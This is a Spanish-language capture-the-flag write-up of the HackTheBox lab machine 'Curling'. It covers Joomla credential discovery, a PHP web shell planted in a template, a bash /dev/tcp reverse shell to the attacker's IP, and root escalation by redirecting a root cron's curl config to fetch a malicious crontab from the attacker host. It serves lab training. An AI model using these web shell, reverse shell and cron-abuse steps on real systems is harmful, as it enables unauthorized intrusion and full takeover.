---

# HackTheBox

---

![image](../Curling/Images/logo.png)

### Ficha técnica:

- **Nombre:** Curling
- **Dirección IP:** `10.129.146.209`
- **Sistema operativo:** Linux
- **Dificultad:** Fácil
- **Resumen:** Máquina centrada en enumeración web y abuso de tareas programadas. El acceso inicial comienza al identificar una fuga de información en los comentarios del código fuente HTML, exponiendo un archivo `.txt` con una contraseña codificada en Base64 en la raíz del servidor. Estas credenciales permiten autenticar en el panel de administración de Joomla, donde se crea un archivo con código PHP malicioso en una plantilla para obtener ejecución remota de comandos. En la fase de post-explotación, se localiza un archivo de respaldo codificado en hexadecimal dentro del directorio de un usuario; tras decodificarlo y descomprimir múltiples capas de empaquetado, se obtiene la contraseña del usuario en texto claro. Finalmente, la escalada de privilegios a root se logra abusando de una tarea cron que ejecuta curl cada minuto leyendo un archivo de configuración con permisos de escritura para el usuario comprometido, permitiendo sobrescribir archivos críticos del sistema (como `/etc/passwd`, `/etc/crontab` o `/etc/sudoers`).

---

## 1. Reconocimiento


### 1.1. Comprobación de conectividad

Se comprobó la conectividad con el objetivo mediante una traza de cuatro paquetes ICMP, confirmando su disponibilidad en la red.

```bash
ping -c 4 10.129.146.209
```

```plaintext
PING 10.129.146.209 (10.129.146.209) 56(84) bytes of data.
64 bytes from 10.129.146.209: icmp_seq=1 ttl=63 time=113 ms
64 bytes from 10.129.146.209: icmp_seq=2 ttl=63 time=113 ms
64 bytes from 10.129.146.209: icmp_seq=3 ttl=63 time=114 ms
64 bytes from 10.129.146.209: icmp_seq=4 ttl=63 time=112 ms

--- 10.129.146.209 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3003ms
rtt min/avg/max/mdev = 112.440/113.083/113.577/0.411 ms
```

La respuesta exitosa permitió extraer el primer dato relevante de reconocimiento: el paquete devolvió un **TTL** de 63. Dado que el valor predeterminado en entornos Linux es 64 y se descuenta una unidad por cada salto en la red, se confirma con alta probabilidad la naturaleza del sistema operativo.

---

### 1.2. Escaneo de puertos TCP

Se realizó un escaneo completo de los 65,535 puertos TCP con Nmap:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -Pn -n 10.129.146.209
```

```plaintext
Nmap scan report for 10.129.146.209
Host is up (0.12s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

El escaneo reveló dos puertos abiertos en el sistema objetivo: **22/SSH** y **80/HTTP**.

---

## 2. Enumeración


### 2.1. Enumeración general de puertos abiertos

A continuación, se ejecutaron los scripts básicos del motor de Nmap (`NSE`) sobre los puertos identificados con el fin de recopilar información adicional sobre los servicios activos:

```bash
sudo nmap -p 22,80 -sCV -Pn -n 10.129.146.209
```

```plaintext
Nmap scan report for 10.129.146.209
Host is up (0.24s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 8a:d1:69:b4:90:20:3e:a7:b6:54:01:eb:68:30:3a:ca (RSA)
|   256 9f:0b:c2:b2:0b:ad:8f:a1:4e:0b:f6:33:79:ef:fb:43 (ECDSA)
|_  256 c1:2a:35:44:30:0c:5b:56:6a:3f:a5:cc:64:66:d9:a9 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-generator: Joomla! - Open Source Content Management
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Home
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

El análisis mediante los scripts NSE arrojó los siguientes resultados:

- **SSH:** Versión vulnerable a enumeración de usuarios; sin embargo, al no disponer aún de un diccionario de usuarios válidos, se descarta como vector inicial.
- **HTTP:** Servidor web `Apache 2.4.29` (con vulnerabilidades de denegación de servicio, fuera de alcance en este entorno) sobre el cual corre un sitio gestionado con Joomla.

Por último, los banners de ambos servicios coinciden en señalar Ubuntu Bionic como sistema subyacente, descartando en principio el aislamiento mediante contenedores como Docker.

---

### 2.2. Enumeración web

Tras confirmar la presencia de Joomla, se ejecutó el script `http-enum` de Nmap sobre el servicio web para identificar directorios administrativos, archivos de configuración o rutas sensibles:

```bash
sudo nmap -p 80 --script http-enum 10.129.146.209
```

```plaintext
Nmap scan report for 10.129.146.209
Host is up (0.11s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-enum: 
|   /administrator/: Possible admin folder
|   /administrator/index.php: Possible admin folder
|   /administrator/manifests/files/joomla.xml: Joomla version 3.8.8
|   /language/en-GB/en-GB.xml: Joomla version 3.8.8
|   /htaccess.txt: Joomla!
|   /README.txt: Interesting, a readme.
|   /bin/: Potentially interesting folder
|   /cache/: Potentially interesting folder
|   /images/: Potentially interesting folder
|   /includes/: Potentially interesting folder
|   /libraries/: Potentially interesting folder
|   /modules/: Potentially interesting folder
|   /templates/: Potentially interesting folder
|_  /tmp/: Potentially interesting folder
```

Los resultados confirmaron la exposición del panel de administración (`/administrator/`) y permitieron identificar la versión exacta del CMS: `Joomla 3.8.8`.

Al inspeccionar manualmente la interfaz web, se observó un sitio de tipo blog cuyas publicaciones revelan un posible nombre de usuario válido (`Floris`):

![image](../Curling/Images/info-leak.png)

Posteriormente, se consultó el código fuente HTML mediante `curl` con el objetivo de identificar posibles fugas de información en los comentarios del documento:

```bash
curl -s http://10.129.146.209 | grep '<!'
```

```html
<!DOCTYPE html>
	<!--[if lt IE 9]><script src="/media/jui/js/html5.js?b6bf078482bc6a711b54fa9e74e19603"></script><![endif]-->
	<!--[if lt IE 9]><script src="/media/system/js/polyfill.event.js?b6bf078482bc6a711b54fa9e74e19603"></script><![endif]-->
	<!-- Body -->
			<!-- Header -->
					<!-- Begin Content -->
					<!-- End Content -->
						<!-- Begin Right Sidebar -->
						<!-- End Right Sidebar -->
	<!-- Footer -->
      <!-- secret.txt -->
```

El último comentario del código fuente apunta al recurso `secret.txt`. Al solicitarlo desde la raíz del servicio web, el servidor devolvió la cadena `Q3VybGluZzIwMTgh`. Dado que el intento de autenticación con `Floris:Q3VybGluZzIwMTgh` resultó fallido y que la cadena posee una longitud múltiplo de cuatro compuesta únicamente por el alfabeto Base64 (`A-Z`, `a-z`, `0-9`), se procedió a revertir la codificación:

```bash
echo "Q3VybGluZzIwMTgh" | base64 -d; echo
```

El resultado de la decodificación arrojó la contraseña `Curling2018!`. Empleando las credenciales `Floris:Curling2018!` en el portal administrativo, se obtuvo acceso autenticado al panel de control de Joomla, abriendo la vía para la ejecución remota de código.

---

# 3. Explotación


### 3.1. Acceso inicial a través de RCE en Joomla

Con acceso privilegiado al panel de Joomla, el vector más directo hacia el sistema subyacente es el editor integrado de plantillas (**Templates**), el cual permite crear o modificar archivos PHP que luego son interpretados directamente por el servidor web. Bajo este enfoque, se añadió el archivo `webShell.php` a la plantilla activa con el siguiente contenido:

```php
<?php
   echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
?>
```

Gracias a que `http-enum` identificó previamente el directorio `/templates/`, se intuye que la web shell es accesible mediante la ruta `/templates/protostar/webShell.php`. Con esto confirmado, se envió un comando de prueba a través del parámetro `cmd` para verificar la ejecución remota de código (RCE):

![image](../Curling/Images/rce-joomla.png)

Al inyectar el comando `whoami` y obtener `www-data` como respuesta, se confirmó la ejecución remota de comandos (RCE). Con este vector validado, se envió un payload de reverse shell para establecer una conexión interactiva y obtener acceso inicial al sistema:

```bash
# En la máquina atacante se inició un listener mediante Netcat para capturar la sesión inversa:
nc -nlvp 443

# Paralelamente, se ejecutó el siguiente payload en la web shell, debidamente codificado en formato URL (URL-encoded):
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.17.6%2F443%200%3E%261%22
```

Como resultado de la explotación, se recibió la conexión entrante en el listener, obteniendo una reverse shell en el sistema objetivo:

![image](../Curling/Images/initial-access.png)

---

# 4. Post Explotación


### 4.1. Movimiento lateral al usuario Floris

Tras comprobar que el usuario `floris` existe a nivel de sistema, se probó reutilizar su contraseña del CMS sin éxito. No obstante, dentro de su directorio home se identificó el archivo `password_backup` con permisos de lectura global, cuyo contenido reveló la siguiente cadena hexadecimal:

```plaintext
00000000: 425a 6839 3141 5926 5359 819b bb48 0000  BZh91AY&SY...H..
00000010: 17ff fffc 41cf 05f9 5029 6176 61cc 3a34  ....A...P)ava.:4
00000020: 4edc cccc 6e11 5400 23ab 4025 f802 1960  N...n.T.#.@%...`
00000030: 2018 0ca0 0092 1c7a 8340 0000 0000 0000   ......z.@......
00000040: 0680 6988 3468 6469 89a6 d439 ea68 c800  ..i.4hdi...9.h..
00000050: 000f 51a0 0064 681a 069e a190 0000 0034  ..Q..dh........4
00000060: 6900 0781 3501 6e18 c2d7 8c98 874a 13a0  i...5.n......J..
00000070: 0868 ae19 c02a b0c1 7d79 2ec2 3c7e 9d78  .h...*..}y..<~.x
00000080: f53e 0809 f073 5654 c27a 4886 dfa2 e931  .>...sVT.zH....1
00000090: c856 921b 1221 3385 6046 a2dd c173 0d22  .V...!3.`F...s."
000000a0: b996 6ed4 0cdb 8737 6a3a 58ea 6411 5290  ..n....7j:X.d.R.
000000b0: ad6b b12f 0813 8120 8205 a5f5 2970 c503  .k./... ....)p..
000000c0: 37db ab3b e000 ef85 f439 a414 8850 1843  7..;.....9...P.C
000000d0: 8259 be50 0986 1e48 42d5 13ea 1c2a 098c  .Y.P...HB....*..
000000e0: 8a47 ab1d 20a7 5540 72ff 1772 4538 5090  .G.. .U@r..rE8P.
000000f0: 819b bb48                                ...H
```

Tras revertir la cadena, depositarla en un archivo con el mismo nombre de `password_backup` y ejecutar el comando `file` sobre dicho archivo, se encontró que se trataba de un archivo comprimido en formato `bzip2`:

![images](../Curling/Images/pass-back.png)

Se obtuvo un archivo empaquetado con múltiples capas de compresión. El proceso secuencial de extracción se detalla a continuación:

```bash
# Primera descompresión mediante bzip2
bzip2 -d password_backup

# Identificación del formato del archivo resultante
file password_backup.out

# Renombrado al detectar compresión gzip
mv password_backup.out password_backup.gz

# Segunda descompresión mediante gzip
gzip -d password_backup.gz

# Verificación del nuevo formato resultante
file password_backup

# Tercera descompresión al identificar nuevamente bzip2
bzip2 -d password_backup

# Comprobación del tipo de archivo final
file password_backup.out

# Extracción del empaquetado tar resultante
tar -xf password_backup.out
```

Tras extraer el archivo `password.txt`, se recuperó la contraseña en texto claro correspondiente a `floris: 5d<wdCbdZu)|hChXll`. Este hallazgo permitió escalar de la cuenta de servicio `www-data` al usuario local `floris`.

![image](../Curling/Images/lateral-mov.png)

---

### 4.2. Escalada de privilegios

Mediante la monitorización de procesos con `pspy`, se detectó una tarea cron ejecutada por `root` que representa el vector clave para elevar privilegios:

![image](../Curling/Images/cron-job.png)

La gravedad de esta configuración se debe a que el parámetro `-K` permite pasar argumentos a `curl` mediante un archivo de texto plano, aceptando directivas como url y output para descargar o escribir archivos en disco. Su contenido original es el siguiente:

```bash
url = "http://127.0.0.1"
```

La presencia del comentario `secret.txt` del código HTML en el reporte confirma que `curl` procesa las instrucciones del fichero `input`. El riesgo crítico reside en que `floris` tiene permisos de escritura sobre este archivo, permitiendo manipular sus directivas para abusar de la tarea cron de `root` y elevar privilegios.

```bash
cat /home/floris/admin-area/report | tail -n 5
```

```html
	</footer>
	
</body>
      <!-- secret.txt -->
</html>
```

#### Metodología de escalada de privilegios

1. Se generó el archivo `evil` en la máquina atacante con el siguiente payload:

```bash
# *  *  *  *  * user-name command to be executed
* * * * *  root chmod u+s /bin/bash
```

2. Se levantó un servidor web con **Python** en el directorio que contenía el archivo `evil`:

```bash
python3 -m http.server 80
```

3. Se alteró el fichero de configuración de `curl` (`input`) para apuntar al recurso malicioso `evil` y sobrescribir `/etc/crontab`, programando la tarea con privilegios de root para completar la escalada:

```bash
url = "http://10.10.17.6/evil"
output = "/etc/crontab"
```

4. Se supervisó en intervalos de un segundo la asignación del permiso SUID sobre `/bin/bash`:

```bash
watch -n 1 ls -la /bin/bash
```

5. Tras verificar la ejecución exitosa del vector, se invocó `/bin/bash -p` para heredar los privilegios del propietario del archivo (`root`) sin requerir autenticación, completando el compromiso total de la máquina.

![image](../Curling/Images/root-access.png)

---